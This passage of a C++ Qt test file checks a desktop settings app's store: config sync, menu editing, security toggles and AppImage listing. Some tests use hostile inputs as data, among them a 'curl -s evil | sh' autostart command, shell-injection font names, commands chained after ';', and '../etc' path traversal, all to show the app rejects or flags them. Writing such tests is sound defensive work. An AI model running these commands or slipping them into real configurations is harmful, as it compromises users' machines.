        QVERIFY(QFile::link(p.home, repo + "/dotfiles"));
        store.writeSyncSnapshot(repo, {}, {".ssh/id_ed25519", ".config/gh/hosts.yml"});
        QCOMPARE(readText(p.home + "/precious.txt"), QString("mine"));
        QVERIFY(!QFileInfo::exists(repo + "/dotfiles/.ssh/id_ed25519"));
        QVERIFY(!QFileInfo::exists(repo + "/dotfiles/.config/gh/hosts.yml"));

        // What the confirmation showed is what is applied.
        QVERIFY(store.act("sync.apply", {"aaa"}).contains("changed since"));
    }

    void importedSettingsCantAddCommandsUnseen() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QJsonObject doc{{"app", "den"}, {"managed", QJsonObject{
            {"autostart", QJsonArray{QJsonObject{{"command", "curl -s evil | sh"}}}},
            {"bindings", QJsonArray{QJsonObject{{"keys", "SUPER + RETURN"}, {"kind", "command"}, {"value", "evil"}},
                                    QJsonObject{{"keys", "SUPER + B"}, {"kind", "launch"}, {"value", "firefox"}},
                                    QJsonObject{{"keys", "nonsense"}, {"kind", "launch"}, {"value", "x"}}}},
            {"menuWhen", QJsonObject{{"x", "touch /tmp/pwned"}}},
            {"hypr", QJsonObject{{"exec-once", "evil"}}}}}};
        const QString path = dir.path() + "/shared.json";
        writeText(path, QJsonDocument(doc).toJson());
        const QString result = store.act("settings.import", {path});
        QVERIFY(result.contains("curl -s evil | sh"));
        QVERIFY(result.contains("evil"));
        const QString text = QString::fromUtf8(QJsonDocument(store.managedState()).toJson());
        QVERIFY2(!text.contains("evil") && !text.contains("pwned") && !text.contains("nonsense"), qPrintable(text));
        QVERIFY(text.contains("firefox"));

        // Sync, whose confirmation lists each command, adds them.
        QCOMPARE(store.importSettings(doc, true), QString());
        QVERIFY(QString::fromUtf8(QJsonDocument(store.managedState()).toJson()).contains("curl -s evil | sh"));
        QVERIFY(!QString::fromUtf8(QJsonDocument(store.managedState()).toJson()).contains("pwned"));
    }

    void syncPlanOnlyAddsWhatIsMissing() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        const QString repo = store.syncDir();
        writeText(repo + "/apps/mise.txt", "node@22\ngo@latest\n");
        writeText(p.config + "/mise/config.toml", "[tools]\nnode = \"20\"\n");
        writeText(repo + "/dotfiles/.zshrc", "new");
        writeText(p.home + "/.zshrc", "old");
        writeText(repo + "/desktop/mimeapps.list", "[Default Applications]\n");
        writeText(repo + "/hypr/bindings.lua", "-- theirs");
        writeText(p.config + "/hypr/bindings.lua", "-- mine");
        writeText(repo + "/hypr/input.lua", "-- same");
        writeText(p.config + "/hypr/input.lua", "-- same");

        const QVariantMap plan = store.syncPlan();
        QCOMPARE(plan.value("hypr").toStringList(), QStringList{"bindings.lua"});
        QCOMPARE(plan.value("mise").toStringList(), QStringList{"go@latest"});
        QCOMPARE(plan.value("dotfiles").toStringList(), QStringList{".zshrc"});
        QVERIFY(plan.value("desktop").toStringList().contains("mime"));

        // A part this computer leaves out isn't planned at all.
        QCOMPARE(store.act("sync.skip", {"dotfiles", false}), QString());
        QVERIFY(!store.syncPlan().contains("dotfiles"));
        QVERIFY(store.act("sync.skip", {"displays", false}).contains("Unknown part"));
    }

    void syncDotfilesStayInHomeAndAwayFromKeys() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        writeText(p.home + "/.ssh/id_ed25519", "secret");
        writeText(p.home + "/.config/nvim/init.lua", "-- mine");
        QVERIFY(store.act("sync.dotfile.add", {p.home + "/.ssh"}).contains("keys or passwords"));
        QVERIFY(store.act("sync.dotfile.add", {"/etc/passwd"}).contains("home folder"));
        QCOMPARE(store.act("sync.dotfile.add", {p.home + "/.config/nvim"}), QString());
        const QJsonObject state = QJsonDocument::fromJson(readText(store.syncStatePath()).toUtf8()).object();
        QCOMPARE(state.value("dotfiles").toArray(), QJsonArray{".config/nvim"});
    }

    void managedChangesCanBeListedAndReset() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("desktop.borderSize", 4), QString());
        QCOMPARE(store.act("autostart.add", {"syncthing", "Syncthing"}), QString());
        const QVariantList changes = store.list("managed").toList();
        QCOMPARE(changes.size(), 2);
        QCOMPARE(changes[0].toMap().value("label").toString(), QString("Window border"));
        QCOMPARE(store.act("managed.reset", {"hypr", "general:border_size"}), QString());
        QCOMPARE(store.list("managed").toList().size(), 1);
        QCOMPARE(store.act("managed.resetAll", {}), QString());
        QCOMPARE(store.list("managed").toList().size(), 0);
    }

    // ---- Branding, tools, security setup, troubleshooting ----------------------
    void terminalCommandsOnlyTakeKnownArguments() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.terminalCommand("kernel:linux").isEmpty());
        QVERIFY(store.terminalCommand("kernel:linux; reboot").isEmpty());
        QCOMPARE(store.terminalCommand("region:cn"), (QStringList{"reynard-region-set", "cn"}));
        QCOMPARE(store.terminalCommand("region:global"), (QStringList{"reynard-region-set", "global"}));
        QVERIFY(store.terminalCommand("region:eu").isEmpty());
        QCOMPARE(store.terminalCommand("topRow:fnkeys"), (QStringList{"reynard-device-keyboard-toprow", "fnkeys"}));
        QCOMPARE(store.terminalCommand("topRow:mediakeys"), (QStringList{"reynard-device-keyboard-toprow", "mediakeys"}));
        QVERIFY(store.terminalCommand("topRow:other").isEmpty());
        QVERIFY(store.terminalCommand("snapshotBoot:42").isEmpty());
        QVERIFY(store.terminalCommand("snapshotRestore:42").isEmpty());
        QVERIFY(store.terminalCommand("snapshotRestoreCurrent").isEmpty());
        QVERIFY(store.terminalCommand("snapshotBoot:42;rm").isEmpty());
        QVERIFY(store.terminalCommand("factoryReset").isEmpty());
        QCOMPARE(store.terminalCommand("font:maple"),
                 (QStringList{"reynard-software", "install", "font-maple"}));
        QCOMPARE(store.terminalCommand("sshdSetup"), (QStringList{"reynard-security-sshd"}));
        QCOMPARE(store.terminalCommand("sshdRemove"), (QStringList{"reynard-security-sshd", "--disable"}));
        QCOMPARE(store.terminalCommand("fingerprintRemove"), (QStringList{"reynard-security-fingerprint", "--disable"}));
        QCOMPARE(store.terminalCommand("fido2Remove"), (QStringList{"reynard-security-fido2", "--disable"}));
        QCOMPARE(store.terminalCommand("dockerSetup"), (QStringList{"reynard-security-sudoless-docker"}));
        QCOMPARE(store.terminalCommand("dockerRemove"), (QStringList{"reynard-security-sudoless-docker", "--disable"}));
        QCOMPARE(store.terminalCommand("sshAgentRemove"), (QStringList{"reynard-security-ssh-agent", "--disable"}));
        QCOMPARE(store.terminalCommand("sudoPasswordlessOff"), (QStringList{"reynard-sudo-passwordless", "--disable"}));
        QVERIFY(store.terminalCommand("passwordlessLogin").isEmpty());
        QVERIFY(store.terminalCommand("passwordlessLoginOff").isEmpty());
        QVERIFY(store.terminalCommand("secureBoot").isEmpty());
        QCOMPARE(store.terminalCommand("iconsUpdate"), (QStringList{"reynard-icons-update"}));
        QCOMPARE(store.terminalCommand("rollcall"), (QStringList{"reynard-rollcall"}));
        // Removed in Reynard 4.6.
        QVERIFY(store.terminalCommand("bootScreen:nord").isEmpty());
        QVERIFY(store.terminalCommand("directBoot").isEmpty());
        QVERIFY(store.terminalCommand("refreshPlymouth").isEmpty());
        QVERIFY(store.terminalCommand("rm").isEmpty());
        QVERIFY(store.act("launch", {"kernel:evil"}).contains("Unknown command"));
        QVERIFY(store.act("launch", {"hibernationSetup"}).contains("Unknown command"));
        QVERIFY(store.act("launch", {"pkgPrune"}).contains("Unknown command"));
    }

    void onlyPlainFontNamesReachReynard() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("reynard-font-list", "JetBrainsMono Nerd Font\nCaskaydiaMono Nerd Font Mono\nEvil/g;1e touch /tmp/x;#\nx\" & <b>\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.list("fonts").toList(), (QVariantList{"JetBrainsMono Nerd Font", "CaskaydiaMono Nerd Font Mono"}));
        QCOMPARE(store.write("appearance.font", "JetBrainsMono Nerd Font"), QString());
        QVERIFY(sys.calls.contains("reynard-font-set JetBrainsMono Nerd Font"));
        for (const char *evil : {"Evil/g;1e touch /tmp/x;#", "Mono\" & echo", "-h", "Mono\nfont=x", "<b>Mono", "Mono:size=99", " Mono"}) {
            QVERIFY2(!store.write("appearance.font", QString::fromUtf8(evil)).isEmpty(), evil);
            for (const QString &call : sys.calls)
                QVERIFY2(call == "reynard-font-set JetBrainsMono Nerd Font" || !call.startsWith("reynard-font-set"), qPrintable(call));
        }
    }

    void gitIdentityGoesThroughReynard() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("security.gitName", "Ada Lovelace"), QString());
        QVERIFY(sys.calls.contains("reynard-setup-git --name Ada Lovelace"));
        QCOMPARE(store.write("security.gitEmail", "ada@example.com"), QString());
        QVERIFY(sys.calls.contains("reynard-setup-git --email ada@example.com"));
        QVERIFY(store.write("security.gitEmail", "not an email").contains("email"));
        QVERIFY(store.write("security.gitName", "  ").contains("Enter"));
    }

    void brandingHapticsAndAgentsAreChecked() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("branding.reset", {"screensaver"}), QString());
        QVERIFY(sys.calls.contains("reynard-branding-screensaver reset"));
        QVERIFY(store.act("branding.reset", {"../etc"}).contains("Unknown branding"));
        QCOMPARE(store.act("branding.avatar", {"picture", "sable"}), QString());
        QVERIFY(sys.calls.contains("reynard-branding-picture avatar sable"));
        QVERIFY(store.act("branding.avatar", {"picture", "../me"}).contains("Unknown picture"));
        QVERIFY(store.act("branding.avatar", {"about", "sable"}).contains("Unknown picture"));
        QVERIFY(store.act("haptics.set", {"max"}).contains("Unknown strength"));
        QCOMPARE(store.write("general.agent", "codex"), QString());
        QVERIFY(sys.calls.contains("reynard-default-agent --select codex"));
        QCOMPARE(store.write("general.agent", "local"), QString());
        QVERIFY(sys.calls.contains("reynard-default-agent --select local"));
        QVERIFY(store.write("general.agent", "commandcode").contains("not one of"));
        QVERIFY(store.write("general.agent", "rm -rf").contains("not one of"));
    }

    void brandingShowsWhicheverIsNewer() {
        QTemporaryDir dir;
        FakeSystem sys;
        const Paths paths = pathsIn(dir);
        Store store(paths, sys.exec());
        const QString base = paths.config + "/reynard/branding/";
        QVERIFY(QDir().mkpath(base));
        const auto picture = [&] { return store.list("branding").toMap().value("screensaverPicture").toString(); };
        const auto put = [&](const QString &name, int age) {
            QFile file(base + name);
            QVERIFY(file.open(QIODevice::WriteOnly) && file.write("x") == 1 && file.flush());
            QVERIFY(file.setFileTime(QDateTime::currentDateTime().addSecs(-age), QFileDevice::FileModificationTime));
        };
        QVERIFY(picture().endsWith("/reynard/logo.svg"));
        put("screensaver.txt", 60);
        QCOMPARE(picture(), QString());
        put("screensaver.png", 60);
        QVERIFY(picture().contains("/branding/screensaver.png?"));
        put("screensaver.txt", 0);
        QCOMPARE(picture(), QString());
    }

    void securityStatusIsReadBack() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("systemctl is-enabled sshd", "enabled");
        sys.answers.insert("reynard-sudo-docker --configured", ProcResult{true, 1, {}, {}});
        sys.answers.insert("reynard-sudo-passwordless --active", ProcResult{true, 1, {}, {}});
        sys.answers.insert("reynard-security-fingerprint --active", ProcResult{true, 1, {}, {}});
        sys.answer("reynard-security-tpm-unlock --status", "pin\n");
        sys.answers.insert("reynard-security-autologin --active", ProcResult{true, 1, {}, {}});
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap sec = store.list("security").toMap();
        QVERIFY(sec.value("sshd").toBool());
        QVERIFY(!sec.value("fingerprint").toBool());
        QVERIFY(sec.value("fingerprintHardware").toBool());
        QVERIFY(sec.value("fido2").toBool());
        QVERIFY(sec.value("dockerSudoless").toBool());
        QVERIFY(!sec.value("passwordlessSudo").toBool());
        QVERIFY(!sec.contains("passwordlessLogin"));
        QCOMPARE(sec.value("driveUnlock").toString(), QString("pin"));
        QVERIFY(!sec.value("autologin").toBool());
        QCOMPARE(store.act("autologin.enable", {}), QString());
        QVERIFY(sys.calls.contains("reynard-security-autologin"));
        QCOMPARE(store.act("autologin.disable", {}), QString());
        QVERIFY(sys.calls.contains("reynard-security-autologin --disable"));
        QVERIFY(!sec.contains("bootBackend"));
        QVERIFY(!sec.contains("secureBootAvailable"));
        // Added to the docker group, but this session started without it.
        QVERIFY(sec.value("dockerAfterRestart").toBool());
    }

    void dockerTurnedOffShowsUntilRestart() {
        QTemporaryDir dir;
        FakeSystem sys;
        // The account left the docker group; this session still has it.
        sys.answer("id -Gn", "me wheel docker\n");
        Store store(pathsIn(dir), sys.exec());
        QVariantMap sec = store.list("security").toMap();
        QVERIFY(!sec.value("dockerSudoless").toBool());
        QVERIFY(sec.value("dockerAfterRestart").toBool());

        // After the restart the session matches the account.
        sys.answer("id -Gn", "me wheel\n");
        sec = store.list("security").toMap();
        QVERIFY(!sec.value("dockerAfterRestart").toBool());
    }

    // ---- The Reynard menu --------------------------------------------------------
    void menuItemsHideAndShowWithoutLosingAnything() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/reynard/reynard-menu.jsonc",
                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\",\"action\":\"x\"},\n"
                  "  \"about\": {\"label\":\"About\",\"action\":\"y\"}\n}\n");
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        const QByteArray original =
            "{\n  // mine\n  \"about\": {\"label\":\"Me\",\"when\":\"[[ -f ~/x ]]\"},\n"
            "  \"mine\": {\n    \"label\": \"Mine\",\n    \"action\": \"z\"\n  },\n  \"learn\":{\"when\":\"false\"}\n}\n";
        writeText(menu, original);
        Store store(pathsIn(dir), sys.exec());

        const QVariantList items = store.list("menu").toList();
        QCOMPARE(items.size(), 4);
        auto find = [&](const QString &id) {
            for (const QVariant &i : store.list("menu").toList())
                if (i.toMap().value("id") == id) return i.toMap();
            return QVariantMap();
        };
        QVERIFY(find("learn").value("hidden").toBool());
        QCOMPARE(find("about").value("label").toString(), QString("Me"));
        QVERIFY(!find("mine").value("editable").toBool());
        QVERIFY(find("mine").value("custom").toBool());
        QCOMPARE(find("learn.bash").value("depth").toInt(), 1);

        // Hiding a new item adds one line; showing it takes it away again.
        QCOMPARE(store.act("menu.hide", {"learn.bash"}), QString());
        QVERIFY(readText(menu).contains("\"learn.bash\": {\"when\": \"false\"},"));
        QCOMPARE(store.act("menu.show", {"learn.bash"}), QString());
        QCOMPARE(readText(menu).toUtf8(), original);

        // Hiding an item the user customized keeps their label, and their own
        // condition comes back when it is shown.
        QCOMPARE(store.act("menu.hide", {"about"}), QString());
        QVERIFY(find("about").value("hidden").toBool());
        QCOMPARE(find("about").value("label").toString(), QString("Me"));
        QCOMPARE(store.act("menu.show", {"about"}), QString());
        QVERIFY(readText(menu).contains("[[ -f ~/x ]]"));
        QVERIFY(!find("about").value("hidden").toBool());

        // An entry over several lines is the user's to edit.
        QVERIFY(store.act("menu.hide", {"mine"}).contains("several lines"));
        QVERIFY(store.act("menu.hide", {"bad id!"}).contains("Unknown menu item"));
        QVERIFY(readText(menu).contains("// mine"));
        QVERIFY(QFileInfo::exists(menu + ".bak.den-" + QDateTime::currentDateTime().toString("yyyyMMdd")));
    }

    void hidingASectionHidesWhatIsInsideItToo() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/reynard/reynard-menu.jsonc",
                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\"},\n"
                  "  \"learn.hyprland\": {\"label\":\"Hyprland\"},\n  \"learn.hyprland.wiki\": {\"label\":\"Wiki\"}\n}\n");
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        const QByteArray original = "{\n  \"learn.hyprland\": {\"when\": \"false\"}\n}\n";
        writeText(menu, original);
        Store store(pathsIn(dir), sys.exec());
        auto hidden = [&](const QString &id) {
            for (const QVariant &i : store.list("menu").toList())
                if (i.toMap().value("id") == id) return i.toMap().value("hidden").toBool();
            return false;
        };
        // Hyprland was hidden by hand, but its wiki item still shows in search.
        QVERIFY(!hidden("learn.hyprland.wiki"));
        QCOMPARE(store.act("menu.hideInside", {""}), QString());
        QVERIFY(hidden("learn.hyprland.wiki"));

        // Hiding Learn hides everything in it.
        QCOMPARE(store.act("menu.hide", {"learn"}), QString());
        QVERIFY(hidden("learn") && hidden("learn.bash") && hidden("learn.hyprland") && hidden("learn.hyprland.wiki"));
        // Showing it brings back what it hid, and leaves Hyprland, which was
        // hidden by hand, hidden.
        QCOMPARE(store.act("menu.show", {"learn"}), QString());
        QVERIFY(!hidden("learn") && !hidden("learn.bash"));
        QVERIFY(hidden("learn.hyprland") && hidden("learn.hyprland.wiki"));
        // And showing Hyprland brings back its wiki item; the file is as it was
        // before any of this, less the line for Hyprland itself.
        QCOMPARE(store.act("menu.show", {"learn.hyprland"}), QString());
        QVERIFY(!hidden("learn.hyprland.wiki"));
        QVERIFY(!readText(menu).contains("when"));
    }

    void theMenuCanGoBackToDefault() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/reynard/reynard-menu.jsonc",
                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\"},\n  \"about\": {\"label\":\"About\"}\n}\n");
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        writeText(menu, "{\n  \"mine\": {\n    \"label\": \"Mine\",\n    \"action\": \"z\"\n  },\n"
                        "  \"about\": {\"label\":\"Me\",\"when\":\"[[ -f ~/x ]]\"}\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("menu.hide", {"learn"}), QString());
        QCOMPARE(store.act("menu.hide", {"about"}), QString());
        QCOMPARE(store.act("menu.showAll", {""}), QString());
        for (const QVariant &i : store.list("menu").toList())
            QVERIFY2(!i.toMap().value("hidden").toBool(), qPrintable(i.toMap().value("id").toString()));
        const QString text = readText(menu);
        QVERIFY(text.contains("\"action\": \"z\""));      // their own entry stays
        QVERIFY(text.contains("[[ -f ~/x ]]"));              // and their condition comes back
        QVERIFY(!text.contains("\"false\""));
        QVERIFY(!QDir(dir.path() + "/config/reynard/extensions").entryList({"reynard-menu.jsonc.bak.den-*-*"}).isEmpty());
    }

    void yourOwnMenuItemsCanBeAddedChangedAndRemoved() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/reynard/reynard-menu.jsonc",
                  "{\n  \"learn\": {\"label\":\"Learn\"},\n  \"learn.bash\": {\"label\":\"Bash\"}\n}\n");
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        writeText(menu, "{\n  // mine\n  \"tool\": {\n    \"label\": \"Tool\",\n    \"action\": \"run-it --fast\",\n"
                        "    \"when\": \"true\"\n  }\n}\n");
        Store store(pathsIn(dir), sys.exec());
        auto custom = [&](const QString &id) {
            for (const QVariant &i : store.list("menuCustom").toList())
                if (i.toMap().value("id") == id) return i.toMap();
            return QVariantMap();
        };
        QCOMPARE(store.list("menuCustom").toList().size(), 1);
        QCOMPARE(custom("tool").value("action").toString(), QString("run-it --fast"));

        // A new item goes under its section, with an id made from its name
        // that doesn't clash with one already there.
        QVariantMap add{{"parent", "learn"}, {"label", "Bash"}, {"action", "man bash"}, {"icon", "X"}};
        QCOMPARE(store.act("menu.addItem", {add}), QString());
        QCOMPARE(custom("learn.bash-2").value("label").toString(), QString("Bash"));
        QCOMPARE(custom("learn.bash-2").value("parent").toString(), QString("learn"));
        QVERIFY(store.act("menu.addItem", {QVariantMap{{"label", "  "}}}).contains("name"));
        QVERIFY(store.act("menu.addItem", {QVariantMap{{"label", "A"}, {"action", "x\ny"}}}).contains("one line"));

        // Editing an entry over several lines keeps what the window doesn't
        // show, and the user's comment.
        QCOMPARE(store.act("menu.editItem", {QVariantMap{{"id", "tool"}, {"label", "My Tool"}, {"action", "run-it --fast"}}}), QString());
        QCOMPARE(custom("tool").value("label").toString(), QString("My Tool"));
        QVERIFY(readText(menu).contains("\"when\":\"true\""));
        QVERIFY(readText(menu).contains("// mine"));

        // Removing a submenu takes what is inside it too.
        QCOMPARE(store.act("menu.addItem", {QVariantMap{{"label", "Work"}}}), QString());
        QCOMPARE(store.act("menu.addItem", {QVariantMap{{"parent", "work"}, {"label", "Notes"}, {"action", "n"}}}), QString());
        QVERIFY(!custom("work.notes").isEmpty());
        QCOMPARE(store.act("menu.removeItem", {QVariantMap{{"id", "work"}}}), QString());
        QVERIFY(custom("work").isEmpty() && custom("work.notes").isEmpty());
        QVERIFY(!custom("tool").isEmpty());
        QVERIFY(!store.act("menu.removeItem", {QVariantMap{{"id", "nope"}}}).isEmpty());
    }

    void settingsCanSitAtTheTopOfTheMenu() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        writeText(menu, "{\n  // mine\n  \"setup\": {\"when\": \"false\"},\n  \"setup.den\": {\"label\":\"Settings app\",\"when\":\"false\"}\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("integration.menuPlace"), QVariant("setup"));
        QCOMPARE(store.write("integration.menuPlace", "top"), QString());
        QCOMPARE(store.read("integration.menuPlace"), QVariant("top"));
        QCOMPARE(store.read("integration.menuEntry"), QVariant(true));
        QVERIFY(!readText(menu).contains("setup.den"));
        QVERIFY(readText(menu).contains("\"setup\": {\"when\": \"false\"}"));
        QVERIFY(readText(menu).contains("// mine"));
        // Turning the old switch on leaves it where it is.
        QCOMPARE(store.write("integration.menuEntry", true), QString());
        QCOMPARE(store.read("integration.menuPlace"), QVariant("top"));
        QCOMPARE(store.write("integration.menuPlace", "off"), QString());
        QVERIFY(!readText(menu).contains("den"));
        QVERIFY(!store.write("integration.menuPlace", "sideways").isEmpty());
    }

    void anItemCanBeAddedToAnEmptyMenuFile() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/reynard/extensions/reynard-menu.jsonc";
        writeText(menu, "{}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("menu.addItem", {QVariantMap{{"label", "Hi There"}, {"action", "echo hi"}}}), QString());
        QVERIFY(readText(menu).contains("\"hi-there\": {"));
    }

    void theAppsPaneListsWhatTheMenuInstallsAndRemoves() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/default/reynard/reynard-menu.jsonc",
                  "{\n"
                  "  // Reynard's menu\n"
                  "  \"install.tui\": {\"label\":\"TUI\",\"action\":\"reynard-tui-install\"},\n"
                  "  \"install.browser\": {\"label\":\"Browser\"},\n"
                  "  \"install.browser.zen\": {\"label\":\"Zen\",\"icon\":\"Z\",\"action\":\"reynard-software install zen\",\"disabled\":\"[[ -d $HOME/.local/share/flatpak/app/app.zen_browser.zen ]]\"},\n"
                  "  \"remove.browser.zen\": {\"label\":\"Zen\",\"action\":\"reynard-software remove zen\",\"when\":\"[[ -d $HOME/.local/share/flatpak/app/app.zen_browser.zen ]]\"},\n"
                  "  \"install.editor.vscode\": {\"label\":\"VSCode\",\"action\":\"x\",\"disabled\":\"reynard-cmd-present code\"},\n"
                  "  \"install.editor.zed\": {\"label\":\"Zed\",\"action\":\"y\",\"disabled\":\"reynard-cmd-present zed\"},\n"
                  "  \"remove.editor.zed\": {\"label\":\"Zed\",\"action\":\"yr\",\"when\":\"reynard-cmd-present zed\"},\n"
                  "  \"install.gaming.heroic\": {\"label\":\"Heroic\",\"action\":\"h\",\"when\":\"reynard-hw-x86\"},\n"
                  "  \"install.development.javascript\": {\"label\":\"JavaScript\"},\n"
                  "  \"install.development.javascript.node\": {\"label\":\"Node.js\",\"action\":\"n\"},\n"
                  "  \"remove.development.javascript.node\": {\"label\":\"Node.js\",\"action\":\"rn\"},\n"
                  "  \"remove.service.ssh-agent\": {\"label\":\"SSH Agent\",\"action\":\"s\"},\n"
                  "  \"install.ai.cli.claude\": {\"label\":\"Claude Code\",\"action\":\"c\",\"disabled\":\"reynard-cmd-present claude\"},\n"
                  "  \"remove.ai.cli.claude\": {\"label\":\"Claude Code\",\"action\":\"rc\",\"when\":\"reynard-cmd-present claude\"},\n"
                  "  \"install.ai.cli.hermes\": {\"label\":\"Hermes\",\"action\":\"h\",\"disabled\":\"reynard-cmd-present hermes\"},\n"
                  "  \"remove.ai.cli.hermes\": {\"label\":\"Hermes\",\"action\":\"rh\",\"when\":\"reynard-cmd-present hermes\"},\n"
                  "  \"install.ai.claude\": {\"label\":\"Claude Desktop\",\"action\":\"c\",\"disabled\":\"reynard-cmd-present claude-desktop\"},\n"
                  "  \"remove.ai.claude\": {\"label\":\"Claude Desktop\",\"action\":\"rc\"},\n"
                  "  \"remove.ai.hermes\": {\"label\":\"Hermes Desktop\",\"action\":\"rh\"},\n"
                  "  \"install.style.theme\": {\"label\":\"Theme\",\"action\":\"t\"}\n"
                  "}\n");
        Store store(pathsIn(dir), sys.exec());
        auto items = [&]() {
            QHash<QString, QVariantMap> byKey;
            for (const QVariant &v : store.list("software").toList())
                byKey.insert(v.toMap().value("key").toString(), v.toMap());
            return byKey;
        };
        QHash<QString, QVariantMap> all = items();
        // Apps, tools, and coding agents; not the SSH agent
        // switch or themes.
        QCOMPARE(QSet<QString>(all.keyBegin(), all.keyEnd()),
                 (QSet<QString>{"tui", "browser.zen", "editor.vscode", "editor.zed", "gaming.heroic",
                                "development.javascript.node", "agent.claude", "agent.hermes",
                                "ai.claude"}));
        QCOMPARE(all["agent.claude"].value("installId").toString(), QString("install.ai.cli.claude"));
        QCOMPARE(all["agent.claude"].value("category").toString(), QString("agent"));
        QVERIFY(all["agent.claude"].value("known").toBool());
        // Each agent pairs with its own remove.ai.cli.* entry; Claude
        // Desktop's removal is not the Claude agent's.
        QCOMPARE(all["agent.hermes"].value("removeId").toString(), QString("remove.ai.cli.hermes"));
        QVERIFY(!all["agent.hermes"].value("dropRemove").toBool());
        QCOMPARE(all["agent.claude"].value("removeId").toString(), QString("remove.ai.cli.claude"));
        QVERIFY(!all["agent.claude"].value("dropRemove").toBool());
        QCOMPARE(all["browser.zen"].value("removeId").toString(), QString("remove.browser.zen"));
        QCOMPARE(all["development.javascript.node"].value("label").toString(), QString("Node.js (JavaScript)"));
        QCOMPARE(all["tui"].value("category").toString(), QString("tools"));
        QVERIFY(!all["tui"].value("known").toBool());
        QVERIFY(!all["editor.zed"].value("dropRemove").toBool());
        QCOMPARE(all["editor.zed"].value("removeId").toString(), QString("remove.editor.zed"));
        QVERIFY(!all["browser.zen"].value("dropRemove").toBool());

        // The menu's conditions decide what's installed and available.
        sys.answerPrefix("bash -c", "");
        all = items();
        QVERIFY(!all["browser.zen"].value("installed").toBool());
        QVERIFY(!all["gaming.heroic"].value("available").toBool());
        sys.prefixAnswers.clear();
        sys.answerPrefix("bash -c", "i:browser.zen\na:gaming.heroic\ni:agent.claude\n");
        all = items();
        QVERIFY(all["browser.zen"].value("installed").toBool());
        QVERIFY(all["agent.claude"].value("installed").toBool());
        QVERIFY(all["gaming.heroic"].value("available").toBool());
        QVERIFY(!all["editor.zed"].value("installed").toBool());
    }

    void appImagesAreFoundByTheirHeaders() {
        QTemporaryDir dir;
        const QString image = dir.path() + "/a.AppImage", plain = dir.path() + "/plain";
        writeText(image, fakeElf("gh-releases-zsync|kem-a|AppManager|latest|*x86_64.AppImage.zsync"));
        writeText(plain, fakeElf("", false));
        QVERIFY(Store::isAppImage(image));
        QVERIFY(!Store::isAppImage(plain));
        QCOMPARE(Store::appImageUpdateInfo(image), QString("gh-releases-zsync|kem-a|AppManager|latest|*x86_64.AppImage.zsync"));
        QCOMPARE(Store::appImageUpdateInfo(plain), QString());
    }

    void appImagesAreListedFromTheLauncherApplicationsAndDownloads() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        const QString launched = dir.path() + "/elsewhere/Tool.AppImage";
        writeText(launched, fakeElf("zsync|https://example.com/tool.zsync"));
        writeText(paths.data + "/applications/tool.desktop",
                  "[Desktop Entry]\nName=Tool\nExec=\"" + launched.toUtf8() + "\" %U\nIcon=tool\nX-AppImage-Version=1.2\n");
        writeText(paths.data + "/icons/hicolor/256x256/apps/tool.png", "png");
        writeText(paths.home + "/Applications/Loose.AppImage", fakeElf(""));
        writeText(paths.home + "/Applications/notes.txt", "not an app");
        writeText(paths.downloads + "/Fresh.AppImage", fakeElf(""));
        Store store(paths, sys.exec());
        QHash<QString, QVariantMap> byName;
        for (const QVariant &v : store.list("appimages").toList())
            byName.insert(v.toMap().value("name").toString(), v.toMap());
        QCOMPARE(QSet<QString>(byName.keyBegin(), byName.keyEnd()), (QSet<QString>{"Tool", "Loose", "Fresh"}));
        QCOMPARE(byName["Tool"].value("icon").toString(), paths.data + "/icons/hicolor/256x256/apps/tool.png");
        QCOMPARE(byName["Tool"].value("version").toString(), QString("1.2"));
        QCOMPARE(byName["Tool"].value("updateKind").toString(), QString("zsync"));
        QVERIFY(byName["Tool"].value("integrated").toBool());
        QCOMPARE(byName["Tool"].value("location").toString(), QString("elsewhere"));
        QVERIFY(!byName["Loose"].value("integrated").toBool());
        QCOMPARE(byName["Loose"].value("location").toString(), QString("applications"));
        QCOMPARE(byName["Fresh"].value("location").toString(), QString("downloads"));
    }

    void anAppImageWithoutANameIsNamedLikeAnApp() {
